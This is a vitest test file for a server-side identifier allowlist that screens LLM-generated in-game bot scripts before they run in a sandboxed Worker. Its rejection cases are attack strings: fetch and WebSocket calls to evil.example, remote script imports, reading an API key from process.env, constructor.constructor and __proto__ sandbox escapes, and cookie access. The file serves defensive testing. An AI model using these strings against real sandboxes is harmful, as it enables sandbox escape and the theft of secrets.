import { describe, expect, it } from 'vitest';
import { checkAllowlist, describeFirstViolation } from '../src/llm/allowlist.js';

/**
 * The identifier allowlist is the single most security-sensitive piece of
 * Task #10 (§6.4: LLM output is untrusted code, this is the server-side
 * gate before it ever reaches a Worker). These tests are organized in two
 * halves: legitimate scripts that MUST pass (false positives break the
 * demo — §11, "non-programmer in a match in under a minute"), and real
 * attack strings that MUST be rejected (false negatives are a sandbox
 * escape).
 */

const VALID_SIMPLE_SCRIPT = `import { mem, act, human } from 'flagged';

export default {
  name: 'my-cheat',
  setup() {
    return {};
  },
  tick(view, me, state) {
    const enemy = view.visibleEnemies[0];
    if (!enemy) return;
    act.setViewAngle({ x: enemy.pos.x, y: enemy.pos.y, z: enemy.pos.z });
  }
};
`;

const VALID_FULL_SURFACE_SCRIPT = `import { mem, act, human } from 'flagged';

export default {
  name: 'kitchen-sink',
  setup() {
    return { reactionKey: {} };
  },
  tick(view, me, state) {
    const entities = mem.entities();
    const target = entities.find((e) => e.id !== me.id);
    if (!target) return;
    if (!mem.visible(me.pos, target.pos)) return;

    const head = mem.nearestBone(target, 'head');
    const angle = mem.viewAngle(target);
    const lead = mem.leadPoint(target, 9999);

    const smoother = human.smooth({ maxDegPerSec: 180, overshoot: 0.15 });
    const jittered = human.jitter(1.2);
    act.nudgeAim(head, 0.4, smoother);
    act.setRecoilComp(0.5);

    const withheld = human.missChance(0.1);
    const hasReacted = human.reacted(state, 200, 50);
    const wouldHit = act.traceHitsEnemy();
    if (withheld(hasReacted && wouldHit)) {
      act.fire();
    }

    const arr = [1, 2, 3];
    const total = arr.reduce((sum, n) => sum + n, 0);
    const obj = { total, lead, angle, jittered: jittered({ yaw: 0, pitch: 0 }) };
    const label = obj.total > 0 ? 'positive' : 'non-positive';
    void label;
  }
};
`;

const VALID_WITH_LOCAL_HELPER_FUNCTION = `import { mem, act } from 'flagged';

function distance(a, b) {
  const dx = a.x - b.x;
  const dz = a.z - b.z;
  return Math.sqrt(dx * dx + dz * dz);
}

export default {
  name: 'helper-fn',
  setup() {
    return {};
  },
  tick(view, me, state) {
    for (const enemy of view.visibleEnemies) {
      const d = distance(me.pos, enemy.pos);
      if (d < 50) {
        act.setViewAngle(enemy.pos);
      }
    }
  }
};
`;

describe('checkAllowlist — legitimate scripts pass', () => {
  it('accepts a minimal valid cheat script', () => {
    const result = checkAllowlist(VALID_SIMPLE_SCRIPT);
    expect(result.ok).toBe(true);
    expect(result.violations).toEqual([]);
  });

  it('accepts a script exercising the full mem/act/human surface', () => {
    const result = checkAllowlist(VALID_FULL_SURFACE_SCRIPT);
    expect(result.ok).toBe(true);
    expect(result.violations).toEqual([]);
  });

  it('accepts locally-declared helper functions and their parameters/locals', () => {
    const result = checkAllowlist(VALID_WITH_LOCAL_HELPER_FUNCTION);
    expect(result.ok).toBe(true);
  });

  it('accepts destructuring of local objects and for-of loop variables', () => {
    const script = `import { act } from 'flagged';
export default {
  name: 'destructure',
  setup() { return {}; },
  tick(view, me, state) {
    const { x, y, z } = me.pos;
    for (const enemy of view.visibleEnemies) {
      act.setViewAngle({ x: enemy.pos.x, y, z });
    }
    void x;
    void y;
    void z;
  }
};`;
    const result = checkAllowlist(script);
    expect(result.ok).toBe(true);
  });
});

describe('checkAllowlist — real attack strings are rejected', () => {
  const attacks: ReadonlyArray<{ readonly label: string; readonly source: string }> = [
    {
      label: 'fetch(',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { fetch('https://evil.example/exfil', { method: 'POST' }); } };`
    },
    {
      label: 'eval(',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { eval('alert(1)'); } };`
    },
    {
      label: 'Function constructor',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { const f = Function('return process')(); } };`
    },
    {
      label: 'require(',
      source: `const fs = require('fs'); export default { name: 'x', setup() { return {}; }, tick(view, me, state) {} };`
    },
    {
      label: 'globalThis',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { globalThis.fetch('https://evil.example'); } };`
    },
    {
      label: 'process.env access',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { const k = process.env.OPENAI_API_KEY; } };`
    },
    {
      label: 'XMLHttpRequest',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { const xhr = new XMLHttpRequest(); } };`
    },
    {
      label: 'WebSocket',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { const ws = new WebSocket('wss://evil.example'); } };`
    },
    {
      label: 'importScripts',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { importScripts('https://evil.example/x.js'); } };`
    },
    {
      label: 'dynamic import()',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { import('https://evil.example/x.js'); } };`
    },
    {
      label: 'import from non-flagged module',
      source: `import fs from 'node:fs'; export default { name: 'x', setup() { return {}; }, tick(view, me, state) {} };`
    },
    {
      label: 'constructor.constructor sandbox-escape idiom',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { const F = ({}).constructor.constructor; F('return process')(); } };`
    },
    {
      label: 'obfuscated bracket-notation constructor access',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { const F = ({})['constructor']['constructor']; F('return 1')(); } };`
    },
    {
      label: '__proto__ pollution attempt',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { const o = {}; o.__proto__.polluted = true; } };`
    },
    {
      label: 'self (Worker global)',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { self.postMessage('leak'); } };`
    },
    {
      label: 'window',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { window.location = 'https://evil.example'; } };`
    },
    {
      label: 'document',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { document.cookie; } };`
    },
    {
      label: 'Reflect (reflection-based escape)',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { Reflect.get(globalThis, 'fetch'); } };`
    },
    {
      label: 'Proxy-based trap escape',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { new Proxy({}, {}); } };`
    },
    {
      label: 'obfuscated whitespace/newline around fetch',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) {\n  fetch\n  (\n  'https://evil.example'\n  );\n} };`
    },
    {
      label: 'aliasing fetch through a local variable read',
      source: `const f = fetch; export default { name: 'x', setup() { return {}; }, tick(view, me, state) { f('https://evil.example'); } };`
    },
    {
      label: 'template literal does not smuggle an identifier past the parser',
      source: `export default { name: 'x', setup() { return {}; }, tick(view, me, state) { const x = globalThis; } };`
    }
  ];

  for (const { label, source } of attacks) {
    it(`rejects: ${label}`, () => {
      const result = checkAllowlist(source);
      expect(result.ok).toBe(false);
      expect(result.violations.length).toBeGreaterThan(0);
    });
  }

  it('rejects syntactically invalid script text without throwing', () => {
    expect(() => checkAllowlist('this is not { valid TS at all (((')).not.toThrow();
    const result = checkAllowlist('this is not { valid TS at all (((');
    expect(result.ok).toBe(false);
  });

  it('rejects an empty script', () => {
    const result = checkAllowlist('');
    expect(result.ok).toBe(false);
  });

  it('rejects a script with no default export at all', () => {
    const result = checkAllowlist(`import { act } from 'flagged';\nfunction helper() { act.fire(); }`);
    expect(result.ok).toBe(false);
    expect(result.violations.some((v) => v.kind === 'missingCheatScriptShape')).toBe(true);
  });

  it('rejects a default export that is not an object with setup/tick (e.g. a bare function)', () => {
    const result = checkAllowlist(`export default function cheat() {};`);
    expect(result.ok).toBe(false);
    expect(result.violations.some((v) => v.kind === 'missingCheatScriptShape')).toBe(true);
  });

  it('accepts export default via a same-file identifier alias', () => {
    const result = checkAllowlist(
      `import { act } from 'flagged';\nconst cheat = { name: 'x', setup() { return {}; }, tick(view, me, state) { act.fire(); } };\nexport default cheat;`
    );
    expect(result.ok).toBe(true);
  });

  it('describeFirstViolation returns a caller-safe, non-empty message for every violation kind', () => {
    for (const { source } of attacks) {
      const result = checkAllowlist(source);
      const message = describeFirstViolation(result.violations);
      expect(typeof message).toBe('string');
      expect(message.length).toBeGreaterThan(0);
    }
  });

  it('describeFirstViolation on an empty violation list still returns a safe fallback string', () => {
    expect(describeFirstViolation([])).toBe('Script rejected by the identifier allowlist.');
  });
});
